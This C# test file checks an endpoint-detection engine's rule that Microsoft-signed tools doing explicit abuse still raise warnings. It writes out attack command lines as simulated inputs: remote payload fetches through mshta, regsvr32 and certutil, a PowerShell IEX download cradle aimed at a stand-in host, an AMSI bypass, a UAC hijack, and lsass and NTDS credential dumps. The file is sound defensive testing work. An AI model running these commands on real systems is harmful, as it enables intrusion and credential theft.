using BruceEDR.Configuration;
using BruceEDR.Core;
using BruceEDR.Detection;
using Xunit;
using static BruceEDR.Tests.FirstInstallScoreTests;

namespace BruceEDR.Tests;

/// <summary>
/// The trusted-signer discount no longer hides explicit abuse (#114, #129). With Microsoft on the trusted list, which is how a
/// new install starts, 30 points came off a Microsoft-signed process at verdict time, so mshta fetching a remote payload (55)
/// was decided on 25, below the warn line, and a Microsoft program copied to a user folder under a system process name was
/// decided on 25 as well. A valid signature of the TOOL is no evidence that THIS USE is innocent, as 3.9.3 decided for the
/// recovery-inhibit rules. A rule marked <c>"undiscounted": true</c> keeps its points whoever signed the program; every other
/// rule is discounted as before. The labs trust nothing, so only a test that trusts Microsoft shows it. Pids and paths are
/// invented; nothing on this PC is opened. In the replay-alone collection because the rule regexes have a wall-clock budget.
/// </summary>
[Collection(ReplayAloneCollection.Name)]
public sealed class UndiscountedRuleTests
{
    private const string Ms = "Microsoft Windows";
    private const string Sys = @"C:\Windows\System32\";
    private const string Alex = @"C:\Users\alex";
    private const string Ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
    private const int Pid = 1000;

    /// <summary>The rules marked, and what makes each explicit abuse (the table the 3.11.1 notes carry).</summary>
    private static readonly string[] Marked =
    {
        "system-process-name-masquerade", "certutil-arguments-on-a-renamed-program", "mshta-remote-payload",
        "regsvr32-remote-scriptlet", "certutil-remote-download", "wmic-remote-xsl-script", "powershell-download-cradle",
        "amsi-bypass-attempt", "uac-bypass-auto-elevate-hijack",
        "lsass-handle-with-vm-read", "ntds-database-access", "ifeo-debugger-write", "winlogon-hook-write",
    };

    private static void Tool(Sim sim, string name, string image, string commandLine, bool user = false)
        => sim.Start(Pid, 900, name, image, user ? SignedUser(Ms, image) : SignedAdmin(Ms, image), commandLine, trusted: true);

    /// <summary>What each marked rule describes, run by a Microsoft-signed program (the discounted case): (points, how).</summary>
    private static readonly Dictionary<string, (int Points, Action<Sim> Run)> Abuse = new()
    {
        ["mshta-remote-payload"] = (55, s => Tool(s, "mshta.exe", Sys + "mshta.exe", "mshta.exe https://example.test/payload.hta")),
        ["regsvr32-remote-scriptlet"] = (60, s => Tool(s, "regsvr32.exe", Sys + "regsvr32.exe", "regsvr32.exe /s /n /u /i:https://example.test/x.sct scrobj.dll")),
        ["certutil-remote-download"] = (55, s => Tool(s, "certutil.exe", Sys + "certutil.exe", "certutil.exe -urlcache -split -f https://example.test/a.bin a.bin")),
        ["wmic-remote-xsl-script"] = (55, s => Tool(s, "wmic.exe", Sys + @"wbem\WMIC.exe", "wmic.exe os get /format:\"https://example.test/x.xsl\"")),
        ["powershell-download-cradle"] = (55, s => Tool(s, "powershell.exe", Ps,
            "powershell.exe -Command \"IEX (New-Object Net.WebClient).DownloadString('https://example.test/a.ps1')\"")),
        // A Microsoft program copied to a user folder under another name: the signature is the original's, the use is not.
        ["certutil-arguments-on-a-renamed-program"] = (55, s => Tool(s, "cu.exe", Alex + @"\AppData\Local\Temp\cu.exe",
            "cu.exe -urlcache -split -f https://example.test/a.bin a.bin", user: true)),
        ["system-process-name-masquerade"] = (55, s => Tool(s, "conhost.exe", Alex + @"\AppData\Local\Temp\conhost.exe", "conhost.exe", user: true)),
        ["amsi-bypass-attempt"] = (65, s =>
        {
            Tool(s, "powershell.exe", Ps, @"powershell.exe -File C:\Users\alex\Documents\tool.ps1");
            s.Script(Pid, "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)");
        }),
        ["uac-bypass-auto-elevate-hijack"] = (55, s => Tool(s, "reg.exe", Sys + "reg.exe",
            @"reg.exe add HKCU\Software\Classes\ms-settings\Shell\Open\command /d C:\Users\alex\Downloads\payload.exe /f")),
        ["lsass-handle-with-vm-read"] = (70, s =>
        {
            s.Start(600, 500, "lsass.exe", Sys + "lsass.exe", SignedAdmin(Ms, Sys + "lsass.exe"), trusted: true, serviceAccount: true);
            Tool(s, "procdump.exe", Sys + "procdump.exe", "procdump.exe -ma lsass.exe");
            s.Open(Pid, 600, 0x0010);
        }),
        ["ntds-database-access"] = (80, s => Tool(s, "ntdsutil.exe", Sys + "ntdsutil.exe",
            "ntdsutil.exe \"ac i ntds\" \"ifm\" \"create full C:\\Temp\\ifm\" q q")),
        ["ifeo-debugger-write"] = (65, s =>
        {
            Tool(s, "reg.exe", Sys + "reg.exe", "reg.exe");
            s.Reg(Pid, @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe", "Debugger");
        }),
        ["winlogon-hook-write"] = (60, s =>
        {
            Tool(s, "reg.exe", Sys + "reg.exe", "reg.exe");
            s.Reg(Pid, @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", "Shell");
        }),
    };

    public static IEnumerable<object[]> MarkedRules() => Marked.Select(r => new object[] { r });

    private static int PointsOf(ProfileSnapshot snap, string rule) => snap.ReasonLog.Where(r => r.RuleId == rule).Sum(r => r.Points);

    // ===================================================================== explicit abuse by a signed tool still warns

    [Theory]
    [MemberData(nameof(MarkedRules))]
    public void A_Microsoft_signed_program_doing_what_the_rule_describes_still_warns_under_both_profiles(string rule)
    {
        var (points, run) = Abuse[rule];
        foreach (var profile in new[] { Aggressive, Neutral })
        {
            var sim = new Sim(profile);
            run(sim);
            var snap = sim.Engine.SnapshotOne(Pid)!;
            Assert.True(snap.Trusted, $"{rule}: the program is signed by a trusted publisher, which is the case that used to be discounted");
            Assert.True(PointsOf(snap, rule) == points, $"{rule}: scored {PointsOf(snap, rule)}: {string.Join(" | ", snap.Reasons)}");
            Assert.True(snap.VerdictScore >= points,
                $"{rule} under {profile.Name}: decided on {snap.VerdictScore} after the signer's discount ({string.Join(" | ", snap.Reasons)})");
            Assert.Contains(sim.Verdicts, v => v.Snapshot.Pid == Pid && v.Verdict >= Verdict.Warn);
            // What the snapshot says was taken off is what was taken off, and never more than the points the rule did not keep.
            Assert.Equal(snap.Score - snap.VerdictScore, snap.TrustDiscount);
            Assert.True(snap.TrustDiscount <= Math.Max(0, snap.Score - points), $"{rule}: a discount of {snap.TrustDiscount} on {snap.Score}");
        }
    }

    [Fact]
    public void A_renamed_Microsoft_signed_conhost_in_a_user_folder_warns_at_55_and_no_longer_stays_at_25()
    {
        // #129: a copy of cmd.exe named conhost.exe in a user folder, signed by Microsoft, scored 55 and was decided on 25.
        foreach (var profile in new[] { Aggressive, Neutral })
        {
            var sim = new Sim(profile);
            Abuse["system-process-name-masquerade"].Run(sim);
            var snap = sim.Engine.SnapshotOne(Pid)!;
            Assert.Equal(55, snap.Score);
            Assert.Equal(55, snap.VerdictScore);
            Assert.Equal(0, snap.TrustDiscount);
            Assert.Contains(sim.Verdicts, v => v.Snapshot.Pid == Pid && v.Verdict == Verdict.Warn);
        }
    }

    [Fact]
    public void The_discount_still_comes_off_everything_a_marked_rule_did_not_give()
    {
        // The cradle is 55 whoever signed PowerShell; the rest of what the process did, here a Run value written afterwards,
        // is discounted as before.
        var sim = new Sim(Neutral);
        Tool(sim, "powershell.exe", Ps,
            "powershell.exe -Command \"IEX (New-Object Net.WebClient).DownloadString('https://example.test/a.ps1')\"");
        sim.Reg(Pid, @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "Updater");
        var snap = sim.Engine.SnapshotOne(Pid)!;
        Assert.Equal(55, PointsOf(snap, "powershell-download-cradle"));
        Assert.True(snap.Score > 55, "the Run value adds to it: " + string.Join(" | ", snap.Reasons));
        Assert.Equal(Math.Max(snap.Score - 30, 55), snap.VerdictScore);
        Assert.True(snap.VerdictScore > 55, "the extra points still come off by the signer's 30, not by more: " + snap.VerdictScore);
        Assert.Equal(snap.Score - snap.VerdictScore, snap.TrustDiscount);
        // The discount the snapshot reports is the one actually taken: the signer's 30 at most, and never more than what was
        // counted beyond the points the cradle kept. The app and /profiles show the verdict score from these two numbers.
        Assert.Equal(Math.Min(30, snap.Score - 55), snap.TrustDiscount);
        string json = System.Text.Json.JsonSerializer.Serialize(snap);
        Assert.Contains($"\"TrustDiscount\":{snap.TrustDiscount}", json);
        Assert.Contains($"\"VerdictScore\":{snap.VerdictScore}", json);

        // And with the extra points gone the whole discount is not taken: the marked rule's 55 stays, so nothing is taken at all.
        var only = new Sim(Neutral);
        Tool(only, "powershell.exe", Ps,
            "powershell.exe -Command \"IEX (New-Object Net.WebClient).DownloadString('https://example.test/a.ps1')\"");
        var alone = only.Engine.SnapshotOne(Pid)!;
        Assert.Equal(55, alone.Score);
        Assert.Equal(0, alone.TrustDiscount);
        Assert.Equal(55, alone.VerdictScore);
    }

    [Fact]
    public void An_operators_exception_takes_back_the_undiscounted_points_with_the_rule_s_own()
    {
        // A vendor program called svchost.exe in Program Files, signed by Microsoft, also writing a Run value: 55 (undiscounted) and
        // 25 (discounted). The operator excepts the masquerade rule for this one file: its 55 goes, and what is left is discounted.
        const string vendor = @"C:\Program Files\Vendor\svchost.exe";
        const string runKey = @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run";
        var sim = new Sim(Neutral);
        sim.Start(Pid, 900, "svchost.exe", vendor, SignedAdmin(Ms, vendor), "svchost.exe", trusted: true);
        sim.Reg(Pid, runKey, "VendorTray");
        var before = sim.Engine.SnapshotOne(Pid)!;
        Assert.Equal(55, PointsOf(before, "system-process-name-masquerade"));
        Assert.Equal(80, before.Score);
        Assert.Equal(55, before.VerdictScore);

        sim.Exceptions = DetectionExceptionList.Compile(
            new[] { new DetectionExceptionConfig { Rule = "system-process-name-masquerade", Path = vendor } },
            p => p.StartsWith(@"C:\Program Files", StringComparison.OrdinalIgnoreCase));
        sim.Engine.Snapshot(onlyContained: false);

        var after = sim.Engine.SnapshotOne(Pid)!;
        Assert.Equal(25, after.Score);
        Assert.Equal(0, after.VerdictScore);         // 25 less the signer's 30: it is what a signed program writing a Run value always was
    }

    // ===================================================================== ordinary use stays quiet

    [Theory]
    [InlineData("certutil.exe", "certutil.exe", @"certutil.exe -verify C:\certs\root.cer")]
    [InlineData("certutil.exe", "certutil.exe", "certutil.exe -store My")]
    [InlineData("mshta.exe", "mshta.exe", @"mshta.exe ""C:\Program Files\Vendor\help.hta""")]
    [InlineData("regsvr32.exe", "regsvr32.exe", @"regsvr32.exe /s ""C:\Program Files\Vendor\shell.dll""")]
    [InlineData("wmic.exe", @"wbem\WMIC.exe", "wmic.exe os get caption,version")]
    [InlineData("powershell.exe", @"WindowsPowerShell\v1.0\powershell.exe", @"powershell.exe -File C:\Scripts\report.ps1")]
    [InlineData("reg.exe", "reg.exe", @"reg.exe export HKCU\Software\Vendor C:\Users\alex\vendor.reg /y")]
    [InlineData("reg.exe", "reg.exe", @"reg.exe query HKCU\Software\Microsoft\Windows\CurrentVersion\Run")]
    public void The_same_signed_tools_on_ordinary_use_score_nothing(string name, string relative, string commandLine)
    {
        foreach (var profile in new[] { Aggressive, Neutral })
        {
            var sim = new Sim(profile);
            Tool(sim, name, Sys + relative, commandLine);
            Assert.Equal(0, sim.Score(Pid));
            Assert.Empty(sim.Verdicts);
        }
    }

    [Fact]
    public void The_genuine_conhost_in_system32_is_not_a_masquerade()
    {
        var sim = new Sim(Neutral);
        sim.Start(700, 600, "services.exe", Sys + "services.exe", SignedAdmin(Ms, Sys + "services.exe"), trusted: true, serviceAccount: true);
        sim.Start(Pid, 700, "conhost.exe", Sys + "conhost.exe", SignedAdmin(Ms, Sys + "conhost.exe"), @"\??\C:\Windows\system32\conhost.exe 0x4", trusted: true);
        Assert.Equal(0, sim.Score(Pid));
    }

    // ===================================================================== the property

    private static DetectionRule Parse(string body, out RuleSet set)
    {
        set = RuleEngine.ParseJson(
            "{ \"rules\": [ { \"id\": \"t1\", \"title\": \"t\", \"score\": 40, \"kinds\": [\"ProcessStart\"], " + body +
            " \"detection\": [ { \"all\": [ { \"field\": \"processName\", \"op\": \"equals\", \"value\": \"x.exe\" } ] } ], " +
            "\"falsePositives\": [ \"none\" ] } ] }", "undiscounted.json");
        return set.Rules.SingleOrDefault()!;
    }

    [Fact]
    public void The_property_defaults_to_false_and_reads_true_and_false()
    {
        Assert.False(Parse("", out var none).Undiscounted);
        Assert.DoesNotContain(none.Errors, e => e.IsBlocking);
        Assert.True(Parse("\"undiscounted\": true,", out _).Undiscounted);
        Assert.False(Parse("\"undiscounted\": false,", out _).Undiscounted);
        Assert.True(Parse("\"undiscounted\": \"true\",", out _).Undiscounted);
    }

    [Fact]
    public void A_value_that_is_not_true_or_false_is_refused_with_the_reason_and_not_read_as_false()
    {
        var rule = Parse("\"undiscounted\": \"sometimes\",", out var set);
        Assert.Null(rule);
        var error = Assert.Single(set.BlockingErrors);
        Assert.Contains("undiscounted", error.Message);
        Assert.Contains("true or false", error.Message);
    }

    [Fact]
    public void The_loader_knows_the_property_so_it_is_not_noted_as_a_field_it_does_not_read()
    {
        Parse("\"undiscounted\": true,", out var set);
        Assert.DoesNotContain(set.Errors, e => e.Message.Contains("unknown field", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void A_mistyped_property_is_noted_with_the_nearest_name()
    {
        Parse("\"undiscounted\": true, \"undiscounte\": true,", out var set);
        Assert.Contains(set.Errors, e => !e.IsBlocking && e.Message.Contains("undiscounte") && e.Message.Contains("did you mean 'undiscounted'"));
    }

    [Fact]
    public void A_rule_that_adds_no_points_has_nothing_to_keep_so_it_is_noted_and_still_loads()
    {
        var rule = Parse("\"undiscounted\": true,", out var set);   // the body's own score is 40: fine
        Assert.NotNull(rule);
        Assert.DoesNotContain(set.Errors, e => e.Message.Contains("adds no points"));

        var zero = RuleEngine.ParseJson(
            "{ \"id\": \"t2\", \"title\": \"t\", \"score\": -20, \"undiscounted\": true, \"kinds\": [\"ProcessStart\"], " +
            "\"detection\": [ { \"all\": [ { \"field\": \"processName\", \"op\": \"equals\", \"value\": \"x.exe\" } ] } ], \"falsePositives\": [\"none\"] }",
            "undiscounted.json");
        Assert.Single(zero.Rules);
        Assert.Contains(zero.Errors, e => !e.IsBlocking && e.Message.Contains("adds no points"));
    }

    // ===================================================================== which rules, and the words

    [Fact]
    public void The_shipped_rules_marked_are_exactly_the_explicit_abuse_ones_and_none_that_management_software_trips()
    {
        var marked = ShippedRules().Rules.Where(r => r.Undiscounted).Select(r => r.Id).OrderBy(i => i, StringComparer.Ordinal).ToArray();
        Assert.Equal(Marked.OrderBy(i => i, StringComparer.Ordinal).ToArray(), marked);

        // Broad rules, the ones an administrator's own tooling trips, stay discounted whatever the list above grows into.
        var broad = new[]
        {
            "powershell-encoded-command", "powershell-stealth-flags", "rundll32-no-export-argument", "lolbin-nonstandard-port",
            "msbuild-from-user-writable-path", "certutil-base64-decode", "bitsadmin-transfer", "wmic-process-call-create",
            "run-key-write", "run-key-write-from-lolbin", "scheduled-task-create-from-lolbin", "scheduled-task-xml-drop",
            "registry-hive-dump-to-file", "browser-login-data-access", "browser-cookie-store-access", "defender-exclusion-added",
        };
        Assert.Empty(marked.Intersect(broad));
    }

    [Fact]
    public void A_marked_rule_still_carries_a_description_and_its_false_positive_notes()
    {
        // A rule that cannot be discounted is one an operator will want to tune, and tunes from what it says it can trip on.
        var marked = ShippedRules().Rules.Where(r => r.Undiscounted).ToArray();
        Assert.NotEmpty(marked);
        foreach (var rule in marked)
            Assert.True(rule.Description.Length > 0 && rule.FalsePositives.Count > 0, rule.Id);
    }

    [Fact]
    public void The_readme_documents_the_property_and_the_principle()
    {
        // Read as prose: a sentence that wraps across a line break is still the same words.
        string readme = System.Text.RegularExpressions.Regex.Replace(
            File.ReadAllText(TeachingFixtures.RepoFile("rules", "detection", "README.md")), @"\s+", " ");
        Assert.Contains("`undiscounted`", readme);
        Assert.Contains("trusted-signer discount", readme);
        Assert.Contains("is no evidence that this use is innocent", readme);
        foreach (string id in Marked) Assert.Contains("`" + id + "`", readme);
    }
}
